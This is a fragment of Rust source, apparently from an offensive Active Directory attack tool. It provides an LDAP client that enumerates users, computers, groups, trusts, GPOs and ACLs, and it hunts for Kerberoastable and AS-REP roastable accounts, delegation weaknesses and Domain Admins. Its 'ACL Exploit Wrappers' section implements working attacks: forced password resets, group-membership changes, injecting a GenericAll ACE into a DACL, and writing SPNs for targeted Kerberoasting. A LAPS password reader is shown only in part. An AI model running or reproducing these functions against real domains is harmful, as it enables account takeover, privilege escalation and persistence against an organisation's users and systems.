                    return Err(OverthroneError::Ldap {
                        target: base.to_string(),
                        reason: format!("Search error: {ldap_err}"),
                    });
                }
            };

            let page_count = rs.len();
            all_entries.extend(rs.into_iter().map(SearchEntry::construct));

            // Extract paged results cookie from response controls
            cookie = extract_paged_cookie(&res.ctrls);

            if cookie.is_empty() || page_count == 0 {
                break;
            }

            debug!(
                "LDAP paged search: {} entries so far, continuing...",
                all_entries.len()
            );
        }

        debug!("LDAP search returned {} entries", all_entries.len());
        Ok(all_entries)
    }

    // =======================================================
    //  User Enumeration
    // =======================================================

    /// Enumerate all user accounts in the domain
    pub async fn enumerate_users(&mut self) -> Result<Vec<AdUser>> {
        info!("Enumerating domain users...");
        let filter = "(&(objectCategory=person)(objectClass=user))";

        let entries = self
            .search_entries(&self.base_dn.clone(), filter, USER_ATTRS)
            .await?;
        let users: Vec<AdUser> = entries.iter().map(parse_ad_user).collect();

        info!("Found {} user accounts", users.len());
        Ok(users)
    }

    /// Find users that are AS-REP Roastable (DONT_REQUIRE_PREAUTH set)
    pub async fn find_asrep_roastable(&mut self) -> Result<Vec<AdUser>> {
        info!("Searching for AS-REP Roastable users...");
        let filter = "(&(objectCategory=person)(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))";

        let entries = self
            .search_entries(&self.base_dn.clone(), filter, USER_ATTRS)
            .await?;
        let users: Vec<AdUser> = entries.iter().map(parse_ad_user).collect();

        info!("Found {} AS-REP Roastable users", users.len());
        for u in &users {
            info!("  -> {}", u.sam_account_name);
        }
        Ok(users)
    }

    /// Find users with SPNs set (Kerberoastable)
    pub async fn find_kerberoastable(&mut self) -> Result<Vec<AdUser>> {
        info!("Searching for Kerberoastable users...");
        let filter = "(&(objectCategory=person)(objectClass=user)(servicePrincipalName=*)(!(sAMAccountName=krbtgt)))";

        let entries = self
            .search_entries(&self.base_dn.clone(), filter, USER_ATTRS)
            .await?;
        let users: Vec<AdUser> = entries.iter().map(parse_ad_user).collect();

        info!("Found {} Kerberoastable users", users.len());
        for u in &users {
            info!(
                "  -> {} (SPNs: {:?})",
                u.sam_account_name, u.service_principal_names
            );
        }
        Ok(users)
    }

    /// Find users with admin privileges (adminCount=1)
    pub async fn find_admin_users(&mut self) -> Result<Vec<AdUser>> {
        info!("Searching for privileged users (adminCount=1)...");
        let filter = "(&(objectCategory=person)(objectClass=user)(adminCount=1))";

        let entries = self
            .search_entries(&self.base_dn.clone(), filter, USER_ATTRS)
            .await?;
        let users: Vec<AdUser> = entries.iter().map(parse_ad_user).collect();

        info!("Found {} admin users", users.len());
        Ok(users)
    }

    /// Find users trusted for constrained delegation
    pub async fn find_constrained_delegation_users(&mut self) -> Result<Vec<AdUser>> {
        info!("Searching for users with constrained delegation...");
        let filter = "(&(objectCategory=person)(objectClass=user)(msDS-AllowedToDelegateTo=*))";

        let entries = self
            .search_entries(&self.base_dn.clone(), filter, USER_ATTRS)
            .await?;
        let users: Vec<AdUser> = entries.iter().map(parse_ad_user).collect();

        info!("Found {} users with constrained delegation", users.len());
        for u in &users {
            info!(
                "  -> {} delegates to: {:?}",
                u.sam_account_name, u.allowed_to_delegate_to
            );
        }
        Ok(users)
    }

    // =======================================================
    //  Computer Enumeration
    // =======================================================

    /// Enumerate all computer accounts in the domain
    pub async fn enumerate_computers(&mut self) -> Result<Vec<AdComputer>> {
        info!("Enumerating domain computers...");
        let filter = "(objectCategory=computer)";

        let entries = self
            .search_entries(&self.base_dn.clone(), filter, COMPUTER_ATTRS)
            .await?;
        let computers: Vec<AdComputer> = entries.iter().map(parse_ad_computer).collect();

        info!("Found {} computer accounts", computers.len());
        Ok(computers)
    }

    /// Find computers with unconstrained delegation
    pub async fn find_unconstrained_delegation(&mut self) -> Result<Vec<AdComputer>> {
        info!("Searching for unconstrained delegation computers...");
        let filter = "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288)(!(userAccountControl:1.2.840.113556.1.4.803:=8192)))";

        let entries = self
            .search_entries(&self.base_dn.clone(), filter, COMPUTER_ATTRS)
            .await?;
        let computers: Vec<AdComputer> = entries.iter().map(parse_ad_computer).collect();

        info!(
            "Found {} unconstrained delegation computers",
            computers.len()
        );
        for c in &computers {
            info!(
                "  -> {} ({})",
                c.sam_account_name,
                c.dns_hostname.as_deref().unwrap_or("?")
            );
        }
        Ok(computers)
    }

    /// Find computers with constrained delegation
    pub async fn find_constrained_delegation_computers(&mut self) -> Result<Vec<AdComputer>> {
        info!("Searching for constrained delegation computers...");
        let filter = "(&(objectCategory=computer)(msDS-AllowedToDelegateTo=*))";

        let entries = self
            .search_entries(&self.base_dn.clone(), filter, COMPUTER_ATTRS)
            .await?;
        let computers: Vec<AdComputer> = entries.iter().map(parse_ad_computer).collect();

        info!("Found {} constrained delegation computers", computers.len());
        for c in &computers {
            info!(
                "  -> {} delegates to: {:?}",
                c.sam_account_name, c.allowed_to_delegate_to
            );
        }
        Ok(computers)
    }

    // =======================================================
    //  Group Enumeration
    // =======================================================

    /// Enumerate all groups in the domain
    pub async fn enumerate_groups(&mut self) -> Result<Vec<AdGroup>> {
        info!("Enumerating domain groups...");
        let filter = "(objectCategory=group)";

        let entries = self
            .search_entries(&self.base_dn.clone(), filter, GROUP_ATTRS)
            .await?;
        let groups: Vec<AdGroup> = entries.iter().map(parse_ad_group).collect();

        info!("Found {} groups", groups.len());
        Ok(groups)
    }

    /// Get members of a specific group by its sAMAccountName
    pub async fn get_group_members(&mut self, group_name: &str) -> Result<Vec<String>> {
        info!("Resolving members of group: {group_name}");
        let filter = format!(
            "(&(objectCategory=group)(sAMAccountName={}))",
            ldap3::ldap_escape(group_name)
        );

        let entries = self
            .search_entries(&self.base_dn.clone(), &filter, GROUP_ATTRS)
            .await?;

        if let Some(entry) = entries.first() {
            let members = get_attr_values(entry, "member");
            info!("Group '{group_name}' has {} direct members", members.len());
            Ok(members)
        } else {
            warn!("Group '{group_name}' not found");
            Ok(Vec::new())
        }
    }

    /// Recursively resolve all members of a group (follows nested groups)
    pub async fn get_group_members_recursive(&mut self, group_dn: &str) -> Result<Vec<String>> {
        info!("Recursive member resolution for: {group_dn}");
        // LDAP_MATCHING_RULE_IN_CHAIN (1.2.840.113556.1.4.1941)
        let filter = format!(
            "(&(objectCategory=person)(objectClass=user)(memberOf:1.2.840.113556.1.4.1941:={}))",
            ldap3::ldap_escape(group_dn)
        );

        let entries = self
            .search_entries(
                &self.base_dn.clone(),
                &filter,
                &["sAMAccountName", "distinguishedName"],
            )
            .await?;

        let members: Vec<String> = entries
            .iter()
            .filter_map(|e| get_first_attr(e, "sAMAccountName"))
            .collect();

        info!("Recursive resolution found {} members", members.len());
        Ok(members)
    }

    /// Get Domain Admins group members
    pub async fn get_domain_admins(&mut self) -> Result<Vec<String>> {
        info!("Resolving Domain Admins...");

        let filter = "(&(objectCategory=group)(sAMAccountName=Domain Admins))";
        let entries = self
            .search_entries(&self.base_dn.clone(), filter, &["distinguishedName"])
            .await?;

        if let Some(entry) = entries.first() {
            let dn = &entry.dn;
            let admins = self.get_group_members_recursive(dn).await?;
            info!("Domain Admins: {} members", admins.len());
            for a in &admins {
                info!("  -> {a}");
            }
            Ok(admins)
        } else {
            warn!("Domain Admins group not found");
            Ok(Vec::new())
        }
    }

    // =======================================================
    //  Transitive Membership
    // =======================================================

    /// Return every account that is transitively a member of Domain Admins.
    /// Uses the LDAP_MATCHING_RULE_IN_CHAIN OID (1.2.840.113556.1.4.1941)
    /// which Active Directory resolves server-side -- no recursive client
    /// enumeration required.  Returns `sAMAccountName` strings.
    pub async fn find_transitive_domain_admins(&mut self) -> Result<Vec<String>> {
        info!("Finding transitive Domain Admins (MATCHING_RULE_IN_CHAIN)...");

        // Step 1: resolve the DN of the Domain Admins group
        let da_filter = "(&(objectCategory=group)(sAMAccountName=Domain Admins))";
        let da_entries = self
            .search_entries(&self.base_dn.clone(), da_filter, &["distinguishedName"])
            .await?;

        let da_dn = match da_entries.first() {
            Some(e) => e.dn.clone(),
            None => {
                warn!("Domain Admins group not found");
                return Ok(Vec::new());
            }
        };

        // Step 2: use LDAP_MATCHING_RULE_IN_CHAIN for transitive membership
        // The filter `(memberOf:1.2.840.113556.1.4.1941:=<DN>)` returns
        // every object that directly or transitively has that value as a
        // member of its memberOf chain -- i.e., all accounts in the group
        // tree regardless of nesting depth.
        let chain_filter = format!("(memberOf:1.2.840.113556.1.4.1941:={})", da_dn);
        let entries = self
            .search_entries(
                &self.base_dn.clone(),
                &chain_filter,
                &["sAMAccountName", "distinguishedName", "objectClass"],
            )
            .await?;

        let members: Vec<String> = entries
            .iter()
            .filter_map(|e| {
                e.attrs
                    .get("sAMAccountName")
                    .and_then(|v| v.first())
                    .cloned()
            })
            .collect();

        info!(
            "Transitive Domain Admins: {} member(s) under '{}'",
            members.len(),
            da_dn
        );
        for m in &members {
            info!("  -> {m}");
        }
        Ok(members)
    }

    // =======================================================
    //  Trust Enumeration
    // =======================================================

    /// Enumerate domain trusts with detailed attribute parsing
    pub async fn enumerate_trusts(&mut self) -> Result<Vec<AdTrust>> {
        info!("Enumerating domain trusts...");
        let filter = "(objectClass=trustedDomain)";
        let trust_base = format!("CN=System,{}", self.base_dn);

        let entries = self
            .search_entries(&trust_base, filter, TRUST_ATTRS)
            .await?;

        let trusts: Vec<AdTrust> = entries.iter().map(parse_ad_trust).collect();

        info!("Found {} domain trusts", trusts.len());
        for t in &trusts {
            let attr_flags = trust_flags::describe(t.trust_attributes);
            info!(
                "  -> {} ({}, {}, attrs=[{}])",
                t.trust_partner,
                t.trust_direction,
                t.trust_type,
                attr_flags.join(", ")
            );
        }
        Ok(trusts)
    }

    // =======================================================
    //  SPN Map Builder
    // =======================================================

    /// Build a map of SPN -> account(s) for all users and computers with SPNs.
    /// Returns `HashMap<String, Vec<String>>` where key is the SPN
    /// (e.g., "MSSQLSvc/db01.corp.local:1433") and value is the list
    /// of accounts that have that SPN registered.
    pub async fn build_spn_map(&mut self) -> Result<HashMap<String, Vec<String>>> {
        info!("Building SPN map...");
        let mut spn_map: HashMap<String, Vec<String>> = HashMap::new();

        // Users with SPNs
        let user_filter = "(&(objectCategory=person)(objectClass=user)(servicePrincipalName=*))";
        let user_entries = self
            .search_entries(
                &self.base_dn.clone(),
                user_filter,
                &["sAMAccountName", "servicePrincipalName"],
            )
            .await?;

        for entry in &user_entries {
            let account = get_first_attr(entry, "sAMAccountName").unwrap_or_default();
            for spn in get_attr_values(entry, "servicePrincipalName") {
                spn_map.entry(spn).or_default().push(account.clone());
            }
        }

        // Computers with SPNs
        let comp_filter = "(&(objectCategory=computer)(servicePrincipalName=*))";
        let comp_entries = self
            .search_entries(
                &self.base_dn.clone(),
                comp_filter,
                &["sAMAccountName", "servicePrincipalName"],
            )
            .await?;

        for entry in &comp_entries {
            let account = get_first_attr(entry, "sAMAccountName").unwrap_or_default();
            for spn in get_attr_values(entry, "servicePrincipalName") {
                spn_map.entry(spn).or_default().push(account.clone());
            }
        }

        info!(
            "SPN map: {} unique SPNs across {} user + {} computer accounts",
            spn_map.len(),
            user_entries.len(),
            comp_entries.len()
        );
        Ok(spn_map)
    }

    // =======================================================
    //  GPO Enumeration
    // =======================================================

    /// Enumerate all Group Policy Objects in the domain.
    /// Returns GPO display names, CNs (GUIDs), SYSVOL paths, and flags.
    pub async fn enumerate_gpos(&mut self) -> Result<Vec<GpoInfo>> {
        info!("Enumerating Group Policy Objects...");
        let filter = "(objectClass=groupPolicyContainer)";

        let entries = self
            .search_entries(&self.base_dn.clone(), filter, GPO_ATTRS)
            .await?;

        let mut gpos = Vec::new();
        for entry in &entries {
            let display_name =
                get_first_attr(entry, "displayName").unwrap_or_else(|| "(unnamed)".to_string());
            let cn = get_first_attr(entry, "cn").unwrap_or_default();
            let gpc_path = get_first_attr(entry, "gPCFileSysPath").unwrap_or_default();
            let when_changed = get_first_attr(entry, "whenChanged");
            let flags = get_attr_u32(entry, "flags");

            info!("  -> {} [{}] -> {}", display_name, cn, gpc_path);

            gpos.push(GpoInfo {
                display_name,
                cn,
                gpc_file_sys_path: gpc_path,
                distinguished_name: entry.dn.clone(),
                when_changed,
                flags,
            });
        }

        info!("Found {} GPOs", gpos.len());
        Ok(gpos)
    }

    // =======================================================
    //  ACL / DACL Enumeration
    // =======================================================

    /// Enumerate DACLs for high-value objects (users, groups, computers, OUs).
    /// Uses the SD_FLAGS control to request only DACL + Owner from the
    /// `nTSecurityDescriptor` attribute, then parses the binary
    /// NT Security Descriptor into structured ACE entries.
    pub async fn enumerate_acls(&mut self, filter: &str) -> Result<Vec<DaclInfo>> {
        info!("Enumerating ACLs with filter: {filter}");

        let base = self.base_dn.clone();
        let sd_flags_raw = encode_control_ber(SD_FLAGS_OID, true, &{
            let mut inner = Vec::new();
            ber_write_integer(&mut inner, SD_FLAGS_DACL_OWNER as i64);
            let mut val = Vec::new();
            val.push(0x30);
            ber_write_length(&mut val, inner.len());
            val.extend(inner);
            val
        });
        let controls = vec![sd_flags_raw];

        let entries: Vec<SearchEntry> = if let Some(raw) = self.raw.as_mut() {
            // Raw backend: use search_with_controls to send SD_FLAGS
            raw.search_with_controls(&base, filter, ACL_ATTRS, &controls)
                .await?
        } else {
            let ldap = self.ldap.as_mut().ok_or_else(|| OverthroneError::Ldap {
                target: self.dc_ip.clone(),
                reason: "No LDAP session available".to_string(),
            })?;
            let sd_ctrl = build_sd_flags_control(SD_FLAGS_DACL_OWNER);
            let (rs, _res) = ldap
                .with_controls(vec![sd_ctrl])
                .search(&base, Scope::Subtree, filter, ACL_ATTRS)
                .await
                .map_err(|e| OverthroneError::Ldap {
                    target: base.clone(),
                    reason: format!("ACL search failed: {e}"),
                })?
                .success()
                .map_err(|e| OverthroneError::Ldap {
                    target: base.clone(),
                    reason: format!("ACL search error: {e}"),
                })?;
            rs.into_iter().map(SearchEntry::construct).collect()
        };

        let mut results = Vec::new();
        let mut missing_sd = 0usize;
        let mut unparsable = 0usize;
        for entry in &entries {
            // nTSecurityDescriptor is a binary attribute
            match entry
                .bin_attrs
                .get("nTSecurityDescriptor")
                .and_then(|v| v.first())
            {
                Some(sd_bytes) => match parse_security_descriptor(sd_bytes) {
                    Ok(dacl) => {
                        results.push(DaclInfo {
                            object_dn: entry.dn.clone(),
                            owner_sid: dacl.0,
                            aces: dacl.1,
                        });
                    }
                    Err(e) => {
                        unparsable += 1;
                        debug!("Failed to parse SD for {}: {e}", entry.dn);
                    }
                },
                None => missing_sd += 1,
            }
        }

        // A bare "0 ACLs" result is otherwise indistinguishable from "nothing
        // dangerous here". Surface it, because the usual causes -- a missing
        // SD_FLAGS control or an account without ReadProperty on
        // nTSecurityDescriptor -- are actionable.
        if !entries.is_empty() && results.is_empty() {
            warn!(
                "ACL enumeration matched {} objects but parsed 0 security descriptors \
                 ({missing_sd} missing nTSecurityDescriptor, {unparsable} unparsable)",
                entries.len()
            );
        }

        info!(
            "Parsed DACLs for {} objects ({} total ACEs)",
            results.len(),
            results.iter().map(|d| d.aces.len()).sum::<usize>()
        );
        Ok(results)
    }

    /// Find objects where a specific SID has dangerous permissions.
    /// Searches for DACLs containing ACEs that grant the given SID
    /// GenericAll, WriteDacl, WriteOwner, GenericWrite, or DCSync rights.
    pub async fn find_abusable_acls(&mut self, trustee_sid: &str) -> Result<Vec<DaclInfo>> {
        let all_acls = self
            .enumerate_acls(
                "(|(objectClass=user)(objectClass=group)(objectClass=computer)(objectClass=organizationalUnit)(objectClass=domain))"
            )
            .await?;

        let mut abusable = Vec::new();
        for dacl in all_acls {
            let dangerous_aces: Vec<AceEntry> = dacl
                .aces
                .iter()
                .filter(|ace| {
                    ace.trustee_sid == trustee_sid
                        && matches!(
                            ace.ace_type,
                            AceType::AccessAllowed | AceType::AccessAllowedObject
                        )
                        && (ace.is_generic_all()
                            || ace.is_write_dacl()
                            || ace.is_write_owner()
                            || ace.is_generic_write()
                            || ace.is_extended_right()
                            || ace.is_write_prop())
                })
                .cloned()
                .collect();

            if !dangerous_aces.is_empty() {
                abusable.push(DaclInfo {
                    object_dn: dacl.object_dn,
                    owner_sid: dacl.owner_sid,
                    aces: dangerous_aces,
                });
            }
        }

        info!(
            "Found {} objects with abusable ACLs for SID {}",
            abusable.len(),
            trustee_sid
        );
        Ok(abusable)
    }

    // =======================================================
    //  Security Descriptor Helpers (for ACL persistence)
    // =======================================================

    /// Read the binary `nTSecurityDescriptor` for an object identified by its full DN.
    /// Uses a base-scoped search with the SD_FLAGS critical control (DACL + Owner) so
    /// that the returned bytes include the DACL and can be modified and written back.
    /// Only works with ldap3 (password / Kerberos) sessions -- raw NTLM sessions cannot
    /// send the SD_FLAGS control.
    pub async fn read_ntsd(&mut self, dn: &str) -> Result<Vec<u8>> {
        let sd_ctrl = build_sd_flags_control(SD_FLAGS_DACL_OWNER);
        let ldap = self.ldap.as_mut().ok_or_else(|| OverthroneError::Ldap {
            target: self.dc_ip.clone(),
            reason: "read_ntsd requires a password/Kerberos session (not raw NTLM)".to_string(),
        })?;

        let (rs, _res) = ldap
            .with_controls(vec![sd_ctrl])
            .search(
                dn,
                Scope::Base,
                "(objectClass=*)",
                &["nTSecurityDescriptor"],
            )
            .await
            .map_err(|e| OverthroneError::Ldap {
                target: dn.to_string(),
                reason: format!("NTSD search failed: {e}"),
            })?
            .success()
            .map_err(|e| OverthroneError::Ldap {
                target: dn.to_string(),
                reason: format!("NTSD search error: {e}"),
            })?;

        let entry = rs
            .into_iter()
            .map(SearchEntry::construct)
            .next()
            .ok_or_else(|| OverthroneError::Ldap {
                target: dn.to_string(),
                reason: "Object not found".to_string(),
            })?;

        entry
            .bin_attrs
            .get("nTSecurityDescriptor")
            .and_then(|v| v.first())
            .cloned()
            .ok_or_else(|| OverthroneError::Ldap {
                target: dn.to_string(),
                reason: "nTSecurityDescriptor attribute missing or empty".to_string(),
            })
    }

    /// Resolve a `sAMAccountName` to its binary `objectSid` bytes.
    /// Searches users, groups, and computers with the given account name and returns
    /// the raw 28-byte binary SID suitable for embedding in ACE structures.
    pub async fn resolve_object_sid_binary(&mut self, sam_account_name: &str) -> Result<Vec<u8>> {
        let base = self.base_dn.clone();
        // LDAP-escape special characters in the account name (RFC 4515)
        let escaped = sam_account_name
            .replace('\\', "\\5c")
            .replace('*', "\\2a")
            .replace('(', "\\28")
            .replace(')', "\\29")
            .replace('\0', "\\00");
        let filter = format!(
            "(&(|(objectClass=user)(objectClass=group)(objectClass=computer))(sAMAccountName={escaped}))"
        );

        let entries: Vec<SearchEntry> = if let Some(raw) = self.raw.as_mut() {
            raw.search(&base, &filter, &["objectSid"]).await?
        } else {
            let ldap = self.ldap.as_mut().ok_or_else(|| OverthroneError::Ldap {
                target: self.dc_ip.clone(),
                reason: "No LDAP session".to_string(),
            })?;
            let (rs, _res) = ldap
                .search(&base, Scope::Subtree, &filter, &["objectSid"])
                .await
                .map_err(|e| OverthroneError::Ldap {
                    target: base.clone(),
                    reason: format!("SID resolve search failed: {e}"),
                })?
                .success()
                .map_err(|e| OverthroneError::Ldap {
                    target: base.clone(),
                    reason: format!("SID resolve search error: {e}"),
                })?;
            rs.into_iter().map(SearchEntry::construct).collect()
        };

        for entry in &entries {
            if let Some(sid_bytes) = entry.bin_attrs.get("objectSid").and_then(|v| v.first()) {
                return Ok(sid_bytes.clone());
            }
        }

        Err(OverthroneError::Ldap {
            target: base,
            reason: format!("Account not found or objectSid missing: {sam_account_name}"),
        })
    }

    /// Resolve a sAMAccountName to its full distinguishedName (DN).
    /// Searches users, groups, and computers.
    pub async fn resolve_sam_to_dn(&mut self, sam_account_name: &str) -> Result<String> {
        let base = self.base_dn.clone();
        let escaped = sam_account_name
            .replace('\\', "\\5c")
            .replace('*', "\\2a")
            .replace('(', "\\28")
            .replace(')', "\\29")
            .replace('\0', "\\00");
        let filter = format!(
            "(&(|(objectClass=user)(objectClass=group)(objectClass=computer))(sAMAccountName={escaped}))"
        );

        let entries: Vec<SearchEntry> = if let Some(raw) = self.raw.as_mut() {
            raw.search(&base, &filter, &["distinguishedName"]).await?
        } else {
            let ldap = self.ldap.as_mut().ok_or_else(|| OverthroneError::Ldap {
                target: self.dc_ip.clone(),
                reason: "No LDAP session".to_string(),
            })?;
            let (rs, _res) = ldap
                .search(&base, Scope::Subtree, &filter, &["distinguishedName"])
                .await
                .map_err(|e| OverthroneError::Ldap {
                    target: base.clone(),
                    reason: format!("DN resolve search failed: {e}"),
                })?
                .success()
                .map_err(|e| OverthroneError::Ldap {
                    target: base.clone(),
                    reason: format!("DN resolve search error: {e}"),
                })?;
            rs.into_iter().map(SearchEntry::construct).collect()
        };

        for entry in &entries {
            if !entry.dn.is_empty() {
                return Ok(entry.dn.clone());
            }
        }

        Err(OverthroneError::Ldap {
            target: base,
            reason: format!("Account not found: {sam_account_name}"),
        })
    }

    // =======================================================
    //  ACL Exploit Wrappers (GenericAll / WriteDACL / ForceChangePassword)
    // =======================================================

    /// Force-change a user's password using the `User-Force-Change-Password`
    /// extended right (does not require knowing the current password).
    /// Requires `ExtendedRight(User-Force-Change-Password)` or `GenericAll` on
    /// the target user object.  Uses the LDAP password modify extended operation
    /// through a `unicodePwd` REPLACE (requires LDAPS or signing).
    pub async fn force_change_password(&mut self, user_dn: &str, new_password: &str) -> Result<()> {
        info!("ACL: Force-changing password for '{}'", user_dn);

        // Encode new password as UTF-16LE, wrapped in double-quotes, as AD requires
        let quoted = format!("\"{}\"", new_password);
        let pwd_utf16: Vec<u8> = quoted
            .encode_utf16()
            .flat_map(|c| c.to_le_bytes())
            .collect();

        self.modify_replace(user_dn, "unicodePwd", &pwd_utf16)
            .await?;
        info!("ACL: Password changed for '{}'", user_dn);
        Ok(())
    }

    /// Add `member_dn` to a group identified by `group_dn`.
    /// Requires `WriteProperty(member)` or `GenericAll` on the group object.
    pub async fn add_member_to_group(&mut self, group_dn: &str, member_dn: &str) -> Result<()> {
        info!("ACL: Adding '{}' to group '{}'", member_dn, group_dn);
        self.modify_add(group_dn, "member", &[member_dn.to_string()])
            .await?;
        info!("ACL: Group membership write succeeded");
        Ok(())
    }

    /// Remove `member_dn` from a group identified by `group_dn`.
    /// Requires `WriteProperty(member)` or `GenericAll` on the group object.
    pub async fn remove_member_from_group(
        &mut self,
        group_dn: &str,
        member_dn: &str,
    ) -> Result<()> {
        info!("ACL: Removing '{}' from group '{}'", member_dn, group_dn);
        self.modify_delete_values(group_dn, "member", &[member_dn.to_string()])
            .await?;
        info!("ACL: Group membership removal succeeded");
        Ok(())
    }

    /// Append a new allow-ACE granting `GenericAll` to `trustee_sid` on
    /// the object at `target_dn`.
    /// Reads the current `nTSecurityDescriptor`, builds a new allow-ACE
    /// (ACCESS_ALLOWED_ACE: ACCESS_MASK=0x000F01FF = GENERIC_ALL), appends
    /// it to the existing DACL, and writes the descriptor back.
    /// Requires `WriteDACL` on the target object.
    pub async fn write_dacl_grant_generic_all(
        &mut self,
        target_dn: &str,
        trustee_sid_bytes: &[u8],
    ) -> Result<()> {
        info!("ACL: Writing GenericAll ACE for trustee on '{}'", target_dn);

        let mut ntsd = self.read_ntsd(target_dn).await?;

        // Safety: validate basic SD header (revision=1, sbz1=0, control, offsets)
        if ntsd.len() < 20 {
            return Err(OverthroneError::Ldap {
                target: target_dn.to_string(),
                reason: "Security descriptor too short to modify".to_string(),
            });
        }

        // Build a minimal ACCESS_ALLOWED_ACE:
        // AceType=0x00, AceFlags=0x00, AceSize=u16, Mask=GENERIC_ALL(0x10000000), Sid=trustee
        let ace_size = 4u16 + 4 + trustee_sid_bytes.len() as u16;
        let mut new_ace = Vec::with_capacity(ace_size as usize);
        new_ace.push(0x00); // AceType: ACCESS_ALLOWED_ACE_TYPE
        new_ace.push(0x00); // AceFlags
        new_ace.extend_from_slice(&ace_size.to_le_bytes()); // AceSize
        new_ace.extend_from_slice(&0x10000000u32.to_le_bytes()); // GENERIC_ALL
        new_ace.extend_from_slice(trustee_sid_bytes);

        // Locate the DACL in the security descriptor.
        // SECURITY_DESCRIPTOR layout (absolute, offset 4 = Control, offset 16 = DaclOffset)
        let dacl_offset_bytes: [u8; 4] =
            ntsd[16..20].try_into().map_err(|_| OverthroneError::Ldap {
                target: target_dn.to_string(),
                reason: "DACL offset bytes malformed in security descriptor".to_string(),
            })?;
        let dacl_offset = u32::from_le_bytes(dacl_offset_bytes) as usize;
        if dacl_offset == 0 || dacl_offset + 8 > ntsd.len() {
            return Err(OverthroneError::Ldap {
                target: target_dn.to_string(),
                reason: "DACL offset invalid in security descriptor".to_string(),
            });
        }

        // ACL layout: Revision(1)+Sbz1(1)+AclSize(2)+AceCount(2)+Sbz2(2)
        // Update AclSize and AceCount
        let old_acl_size =
            u16::from_le_bytes([ntsd[dacl_offset + 2], ntsd[dacl_offset + 3]]) as usize;
        let ace_count = u16::from_le_bytes([ntsd[dacl_offset + 4], ntsd[dacl_offset + 5]]);

        let new_acl_size = (old_acl_size + new_ace.len()) as u16;
        let new_ace_count = ace_count + 1;

        // Insert the new ACE at the end of the DACL
        let insert_pos = dacl_offset + old_acl_size;
        ntsd.splice(insert_pos..insert_pos, new_ace.iter().cloned());

        // Update AclSize and AceCount in the DACL header
        ntsd[dacl_offset + 2..dacl_offset + 4].copy_from_slice(&new_acl_size.to_le_bytes());
        ntsd[dacl_offset + 4..dacl_offset + 6].copy_from_slice(&new_ace_count.to_le_bytes());

        // Write the modified security descriptor back
        self.modify_replace(target_dn, "nTSecurityDescriptor", &ntsd)
            .await?;

        info!(
            "ACL: GenericAll ACE written to '{}' (DACL now {} ACEs)",
            target_dn, new_ace_count
        );
        Ok(())
    }

    /// Set the `servicePrincipalName` attribute on `target_dn` to `spn`.
    /// With `WriteProperty(servicePrincipalName)` or `GenericAll`, this
    /// enables targeted Kerberoasting of any user account.
    pub async fn write_spn(&mut self, target_dn: &str, spn: &str) -> Result<()> {
        info!("ACL: Writing SPN '{}' on '{}'", spn, target_dn);
        self.modify_add(target_dn, "servicePrincipalName", &[spn.to_string()])
            .await?;
        info!("ACL: SPN write succeeded");
        Ok(())
    }

    /// Remove an SPN from `target_dn` (cleanup after targeted Kerberoasting).
    pub async fn remove_spn(&mut self, target_dn: &str, spn: &str) -> Result<()> {
        info!("ACL: Removing SPN '{}' from '{}'", spn, target_dn);
        self.modify_delete_values(target_dn, "servicePrincipalName", &[spn.to_string()])
            .await?;
        Ok(())
    }

    // =======================================================
    //  Custom Queries
    // =======================================================

    /// Execute a raw LDAP search with a custom filter and attributes
    pub async fn custom_search(
        &mut self,
        filter: &str,
        attrs: &[&str],
    ) -> Result<Vec<SearchEntry>> {
        self.search_entries(&self.base_dn.clone(), filter, attrs)
            .await
    }

    /// Execute a raw LDAP search with a custom base DN
    pub async fn custom_search_with_base(
        &mut self,
        base_dn: &str,
        filter: &str,
        attrs: &[&str],
    ) -> Result<Vec<SearchEntry>> {
        self.search_entries(base_dn, filter, attrs).await
    }

    // =======================================================
    //  Full Domain Enumeration
    // =======================================================

    /// Perform comprehensive domain enumeration in one shot.
    /// Calls all enumeration functions and returns a consolidated report.
    pub async fn full_enumeration(&mut self) -> Result<DomainEnumeration> {
        info!("=== Starting full domain enumeration ===");

        let users = self.enumerate_users().await?;
        let computers = self.enumerate_computers().await?;
        let groups = self.enumerate_groups().await?;
        let trusts = self.enumerate_trusts().await?;
        let kerberoastable = self.find_kerberoastable().await?;
        let asrep_roastable = self.find_asrep_roastable().await?;
        let unconstrained_delegation = self.find_unconstrained_delegation().await?;
        let constrained_delegation_users = self.find_constrained_delegation_users().await?;
        let constrained_delegation_computers = self.find_constrained_delegation_computers().await?;
        let domain_admins = self.get_domain_admins().await?;
        let spn_map = self.build_spn_map().await.unwrap_or_default();
        let gpos = self.enumerate_gpos().await.unwrap_or_default();
        // ACL enumeration is expensive; best-effort for high-value objects
        let acl_entries = self
            .enumerate_acls("(|(adminCount=1)(objectClass=domain))")
            .await
            .unwrap_or_default();
        // Build SID -> name map for ACL graph ingestion
        let sid_to_name = build_sid_map(self).await;

        let result = DomainEnumeration {
            domain: self.domain.clone(),
            base_dn: self.base_dn.clone(),
            users,
            computers,
            groups,
            trusts,
            kerberoastable,
            asrep_roastable,
            unconstrained_delegation,
            constrained_delegation_users,
            constrained_delegation_computers,
            domain_admins,
            spn_map,
            gpos,
            acl_entries,
            sid_to_name,
        };

        info!("=== Domain enumeration complete ===");
        info!("  Users:                  {}", result.users.len());
        info!("  Computers:              {}", result.computers.len());
        info!("  Groups:                 {}", result.groups.len());
        info!("  Trusts:                 {}", result.trusts.len());
        info!("  Kerberoastable:         {}", result.kerberoastable.len());
        info!("  AS-REP Roastable:       {}", result.asrep_roastable.len());
        info!(
            "  Unconstrained Deleg:    {}",
            result.unconstrained_delegation.len()
        );
        info!(
            "  Constrained Deleg Users:{}",
            result.constrained_delegation_users.len()
        );
        info!(
            "  Constrained Deleg PCs:  {}",
            result.constrained_delegation_computers.len()
        );
        info!("  Domain Admins:          {}", result.domain_admins.len());
        info!("  SPN entries:            {}", result.spn_map.len());
        info!("  GPOs:                   {}", result.gpos.len());
        info!("  ACL objects:            {}", result.acl_entries.len());

        Ok(result)
    }

    // =======================================================
    //  LAPS Password Reading
    // =======================================================

    /// Read LAPS (Local Administrator Password Solution) passwords from AD.
    /// Queries computer objects for:
    ///   - `ms-Mcs-AdmPwd` (LAPS v1)
    ///   - `ms-Mcs-AdmPwdExpirationTime` (LAPS v1 expiry)
    ///   - `msLAPS-Password` (Windows LAPS / LAPS v2)
    ///     Returns only computers where the password is readable.
    pub async fn read_laps_passwords(
        &mut self,
        computer_filter: Option<&str>,
    ) -> Result<Vec<LapsResult>> {
        info!("Querying LAPS passwords...");

        let filter = match computer_filter {
            Some(name) => format!(
